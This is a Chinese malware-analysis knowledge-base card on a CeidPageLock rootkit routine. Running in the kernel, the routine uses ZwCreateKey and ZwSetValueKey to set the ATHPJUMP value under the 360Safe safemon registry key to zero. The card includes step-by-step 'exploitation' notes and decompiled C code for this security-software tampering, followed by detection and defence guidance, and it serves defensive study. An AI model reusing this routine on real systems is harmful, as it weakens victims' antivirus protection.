---
id: code-analysis-reverse-windows-rootkit-safemon-registry-athpjump-zero
title: 内核 rootkit 安装期写 360Safe safemon 注册表：ZwCreateKey 打开 \Registry\Machine\Software\Wow6432Node\360Safe\safemon 后 ZwSetValueKey 把 ATHPJUMP 置 0
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: rootkit-zwsetvaluekey-safemon-athpjump-zero
tags:
- reverse
- windows
- kernel
- rootkit
- registry
- zwcreatekey
- zwsetvaluekey
- safemon
- 360safe
- av-tamper
- malware-analysis
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1436
  verified_at: '2026-12-20T18:58:48+08:00'
  notes: 已对照原文与图 13 核对：safemon_registry_method() 的 ZwCreateKey(\Registry\Machine\Software\Wow6432Node\360Safe\safemon, 0xF003F, Length=24, Attributes=64) 与 ZwSetValueKey(ATHPJUMP, REG_DWORD, 0)、_lg_Delay_Method(2000) 与截图逐行一致；原文未解释 ATHPJUMP 语义，卡内已注明（未实测）
url: /docs/code-analysis/reverse/windows/code-analysis-reverse-windows-rootkit-safemon-registry-athpjump-zero/
draft: false
kb_aliases:
- safemon_registry_method
- ATHPJUMP
- 360Safe safemon 注册表
- ZwSetValueKey 改安全软件注册表
- 内核态写注册表
- 360 safemon 配置篡改
- rootkit 注册表写入
- CeidPageLock safemon
---

## 一句话结论

CeidPageLock 的 rootkit 在安装阶段带了一个内核函数 `safemon_registry_method()`：`RtlInitUnicodeString` 拼出 `\Registry\Machine\Software\Wow6432Node\360Safe\safemon`，填 `OBJECT_ATTRIBUTES`（Length=24、Attributes=64 即 OBJ_CASE_INSENSITIVE）后用 `ZwCreateKey(..., 0xF003F, ...)` 打开 360 安全卫士 safemon 键，再 `ZwSetValueKey` 把 `ATHPJUMP`（REG_DWORD）写成 0，随后 `_lg_Delay_Method(2000)` 延时 2000ms。原文说这是 rootkit 安装过程的一部分，未解释 `ATHPJUMP` 的具体语义。

## 原理

- **做法**：内核驱动直接调 `ZwCreateKey` / `ZwSetValueKey` 改注册表，不经过用户态 API，也不受用户态安全软件 hook 的约束（Ring0 直接进入内核注册表管理）。`0xF003F` 是接近 KEY_ALL_ACCESS 的访问掩码；`OBJECT_ATTRIBUTES.ObjectName` 指向完整 `\Registry\...` 路径、`RootDirectory=0` 即从根键开始；`Attributes=64`（0x40）为 `OBJ_CASE_INSENSITIVE`。
- **目标**：`Wow6432Node` 说明是 64 位系统上的 32 位注册表视图（360Safe safemon 组件所在位置）。写入的值名 `ATHPJUMP`、类型 REG_DWORD（4）、数据 0（4 字节）。
- **时机**：驱动在开机时随标准系统驱动一起启动（原文），safemon 注册表动作属于 rootkit 安装过程的一部分；原文未说明 `ATHPJUMP` 的用途和置 0 的后果（不能确定是否直接对应关闭防护）。
- **代码特征**：IDA 反编译里带 `_success` / `_lg_Delay_Method` 这类符号（图 13 的 `safemon_registry_method()`）；`ZwCreateKey` 返回成功（`success >= 0`）才继续写值。
- **局限**：需要内核权限与目标机器上存在 360Safe safemon 键；效果依赖 360 对该值的解释（原文未给出）。

## 触发条件

- 内核驱动（rootkit）加载并执行到安装流程（原文：rootkit 安装过程的一部分）。
- 目标机器装有 360 安全软件（存在 `HKLM\Software\Wow6432Node\360Safe\safemon` 键）。
- 驱动可调用 `ZwCreateKey` / `ZwSetValueKey`（内核态，Windows 默认导出）。

## 利用步骤

1. `RtlInitUnicodeString` 构造 `\Registry\Machine\Software\Wow6432Node\360Safe\safemon`。
2. 填 `OBJECT_ATTRIBUTES`：Length=24、RootDirectory=0、Attributes=64、ObjectName=&str、SecurityDescriptor=0、SecurityQualityOfService=0。
3. `ZwCreateKey(&keyhandle, 0xF003F, &object_attributes, 0, 0, 0, 0)`，成功则继续。
4. `RtlInitUnicodeString(..., L"ATHPJUMP")`，`ZwSetValueKey(keyhandle, &str, 0, 4, &key_value /*=0*/, 4)`。
5. `_lg_Delay_Method(2000)` 延时 2000ms。

## PoC

图 13 的 IDA 反编译（`safemon_registry_method()`，精简整理，变量名按原文）：

```c
int safemon_registry_method()
{
  int key_value = 0;
  OBJECT_ATTRIBUTES object_attributes;
  UNICODE_STRING safemon_registry_string;
  HANDLE keyhandle;

  RtlInitUnicodeString(&safemon_registry_string,
      L"\\Registry\\Machine\\Software\\Wow6432Node\\360Safe\\safemon");
  object_attributes.Length = 24;
  object_attributes.RootDirectory = 0;
  object_attributes.Attributes = 64;                 /* OBJ_CASE_INSENSITIVE */
  object_attributes.ObjectName = &safemon_registry_string;
  object_attributes.SecurityDescriptor = 0;
  object_attributes.SecurityQualityOfService = 0;
  ZwCreateKey(&keyhandle, 0xF003Fu, &object_attributes, 0, 0, 0, 0);
  if ( success >= 0 ) {
    RtlInitUnicodeString(&safemon_registry_string, L"ATHPJUMP");
    ZwSetValueKey(keyhandle, &safemon_registry_string, 0, 4u, &key_value, 4u);
    _lg_Delay_Method(2000);
  }
  return result;
}
```

说明：原文未给该函数的汇编地址与所属驱动导出名；本卡按截图转写、未复现。

## 变体与关联

- 其他「驱动/内核层关安全软件」：[[pentest-privilege-escalation-byod-edr-kernel-callback-tamper-registry-start-disable]]（改注册表 Start=4 禁用 EDR 组件）、[[pentest-privilege-escalation-byovd-zemana-trusted-list-terminate]]、[[pentest-c2-purplefox-driver-ioctl-minifilter-unload-process-kill-irp-file-ops]]、[[pentest-c2-androm-av-token-integrity-thread-wm-quit-terminate]]。
- 同文技术：[[code-analysis-reverse-windows-rootkit-afd-fastiodevicecontrol-http-content-replace]]（AFD 层 HTTP 响应替换）。
- Rootkit 注册表隐藏对照：[[code-analysis-reverse-windows-rootkit-ssdt-zwenumeratekey-hide-service]]（SSDT Hook ZwEnumerateKey 隐藏服务项）。
- 边界：原文未解释 `ATHPJUMP` 语义与置 0 的效果，本卡只确认「内核写该值」这一事实。

## 检测与防御

- 注册表监控：`HKLM\Software\Wow6432Node\360Safe\safemon\ATHPJUMP` 被改为 0 时告警（Sysmon 注册表事件/内核 ETW 注册表回调）。
- 驱动监控：开机启动的 32 位内核驱动、使用已撤销证书签名的驱动（原文驱动的公司签名证书已被发布者吊销）应被拦截/告警；驱动加载后对 360 注册表键的写入属异常行为。
- 安全软件自我保护：启用 safemon 自身保护，尽量以更高权限/内核回调保护自己的配置键；升级安全软件。
- 关联 IOC 与同文 AFD 行为告警可一起看。
